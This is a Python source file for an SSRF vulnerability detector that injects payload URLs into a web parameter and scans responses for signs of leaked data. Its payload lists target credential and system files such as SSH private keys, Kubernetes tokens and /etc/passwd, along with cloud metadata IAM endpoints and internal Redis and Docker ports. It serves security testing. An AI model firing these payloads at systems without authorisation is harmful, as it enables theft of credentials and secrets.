# -*- coding: utf-8 -*-
"""
Axiom SSRF Detector (服务端请求伪造检测算子)
Aimy tools.ssrf_detector 的高保真迁移。纯 HTTP 检测逻辑，通过注入的 sess 出网。
带外 (OOB) 与原始 socket 监听已依据 Axiom AD-06 规范彻底桩化 (DEFERRED)。
"""
import random
import re
import string
import urllib.parse
from typing import Any, Dict, List, Optional

try:
    import requests
except ImportError:
    requests = None


class _NoOpSession:
    """Fail-closed transport placeholder when no session is injected."""
    verify = False

    def get(self, url, **kwargs):
        raise RuntimeError("No transport injected; fail closed.")

    def post(self, url, **kwargs):
        raise RuntimeError("No transport injected; fail closed.")

    def options(self, url, **kwargs):
        raise RuntimeError("No transport injected; fail closed.")

    def request(self, method, url, **kwargs):
        raise RuntimeError("No transport injected; fail closed.")


class OOBListener:
    """Stub for deferred OOB listener per Axiom AD-06."""
    def __init__(self, *args, **kwargs):
        self.running = False
    def start(self):
        return None
    def stop(self):
        pass


class DnsOobListener:
    """Stub for deferred DNS OOB listener per Axiom AD-06."""
    def __init__(self, *args, **kwargs):
        self.running = False
    def start(self):
        return None
    def stop(self):
        pass


def build_url(base_url: str, param: str, value: str) -> str:
    parsed = urllib.parse.urlparse(base_url)
    query = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    query[param] = [value]
    new_query = urllib.parse.urlencode(query, doseq=True)
    return urllib.parse.urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))


from axiom.utils.logging import get_logger

logger = get_logger("ssrf_detector")

SSRF_EVIDENCE_PATTERNS = [
    r"root:.*:0:0:",
    r"root:[^:]+:\d+:\d+",
    r"uid=\d+\([\w]+\)",
    r"gid=\d+\([\w]+\)",
    r"\[root\].*#!/bin/bash",
    r"ami-[a-z0-9]{17}",
    r"ami-id",
    r"instance-id",
    r"instance-type",
    r"local-hostname",
    r"local-ipv4",
    r"public-hostname",
    r"public-ipv4",
    r"security-credentials",
    r"iam/security-credentials",
    r"AWS_SECRET_ACCESS_KEY",
    r"AWS_ACCESS_KEY_ID",
    r"MetaData",
    r"user-data",
    r"<html><head><title>Bucket: ",
    r"ListBucketResult",
    r"<Name>",
    r"<Contents>",
    r"<Key>",
    r"project-id",
    r"user-id",
]

SSRF_URLS = [
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/user-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin",
    "http://169.254.169.254/",
    "http://127.0.0.1:22",
    "http://127.0.0.1:80",
    "http://127.0.0.1:443",
    "http://127.0.0.1:8080",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:27017",
    "http://127.0.0.1:9200",
    "http://127.0.0.1:5432",
    "http://127.0.0.1:8000",
    "http://127.0.0.1:8443",
    "dict://127.0.0.1:6379/info",
    "gopher://127.0.0.1:6379/_info",
    "http://127.0.0.1:8080/actuator/health",
    "http://127.0.0.1:2375/version",
    "http://127.0.0.1:2376/version",
    "http://127.0.0.1:11211/",
    "file:///proc/self/environ",
    "file:///proc/self/cmdline",
    "file:///proc/1/cwd/app/config/database.yml",
    "file:///etc/nginx/nginx.conf",
    "file:///etc/nginx/sites-enabled/default",
    "file:///etc/apache2/apache2.conf",
    "file:///var/log/nginx/access.log",
    "file:///var/log/apache2/access.log",
    "file:///etc/ssh/sshd_config",
    "file:///root/.ssh/id_rsa",
    "file:///home/ubuntu/.ssh/authorized_keys",
    "file:///var/run/secrets/kubernetes.io/serviceaccount/token",
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://169.254.169.254/metadata/v1.json",
    "http://169.254.169.254/metadata/v1/user-data",
    "http://169.254.169.254/2009-04-04/meta-data/",
    "http://metadata.tencentyun.com/latest/meta-data/",
    "http://100.100.100.200/latest/meta-data/",
    "ftp://ftp.gnu.org/",
    "ldap://127.0.0.1:389/",
    "sftp://127.0.0.1:22/",
]

INTERNAL_PROBES = [
    "http://127.0.0.1:8080/",
    "http://127.0.0.1:80/",
    "http://localhost/",
    "http://127.0.0.1:3000/",
    "http://127.0.0.1:5000/",
    "http://127.0.0.1:9000/",
    "http://127.0.0.1:9090/",
    "http://127.0.0.0:8080/",
    "http://0.0.0.0:8080/",
    "http://[::]:8080/",
    "http://10.0.0.1:80/",
    "http://172.16.0.1:80/",
    "http://192.168.1.1:80/",
]


def _get_lan_ip() -> str:
    return "127.0.0.1"


def _is_local_target(url: str) -> bool:
    parsed = urllib.parse.urlparse(url)
    host = parsed.hostname or ""
    if host in ("localhost", "127.0.0.1", "0.0.0.0", "::1"):
        return True
    if host.startswith("10.") or host.startswith("172.") or host.startswith("192.168."):
        return True
    return False


def _test_oob(url: str, param: str, sess: Any,
              timeout: float, custom_callback: Optional[str] = None) -> dict:
    return {
        "vulnerable": False,
        "type": None,
        "evidence": [],
        "payload": None,
        "oob_methods": [],
        "note": "OOB capabilities deferred per Axiom AD-06.",
    }


def check(url: str, param: str, sess: Optional[Any] = None,
          timeout: float = 10.0, oob_server: Optional[str] = None) -> dict:
    if sess is None:
        sess = _NoOpSession()
    result = {
        "vulnerable": False,
        "type": None,
        "evidence": [],
        "payload": None,
        "oob_tested": False,
        "oob_server_used": oob_server,
        "confidence": "low",
        "confirmed": False,
        "oob_methods": [],
    }

    for ssrf_url in SSRF_URLS:
        try:
            r = sess.get(build_url(url, param, ssrf_url), timeout=timeout)
            for pat in SSRF_EVIDENCE_PATTERNS:
                if re.search(pat, r.text, re.IGNORECASE):
                    result["vulnerable"] = True
                    result["type"] = "disclosure"
                    result["confidence"] = "high"
                    result["confirmed"] = True
                    result["evidence"].append("ssrf: %s => <%s>" % (ssrf_url[:30], pat[:20]))
                    result["payload"] = ssrf_url
                    break
        except Exception as e:
            logger.debug("ssrf url %s: %s", ssrf_url[:30], e)
        if result["vulnerable"]:
            return result

    if not result["vulnerable"]:
        for internal_url in INTERNAL_PROBES:
            try:
                r = sess.get(build_url(url, param, internal_url), timeout=timeout)
                if r.status_code not in (404, 502, 503) and len(r.text) > 10:
                    result["vulnerable"] = True
                    result["type"] = "internal_reachable"
                    result["confidence"] = "medium"
                    result["evidence"].append("ssrf: %s => %d bytes, %d" % (
                        internal_url[:20], len(r.text), r.status_code))
                    result["payload"] = internal_url
                    break
            except Exception as e:
                logger.debug("ssrf internal %s: %s", internal_url[:20], e)

    return result
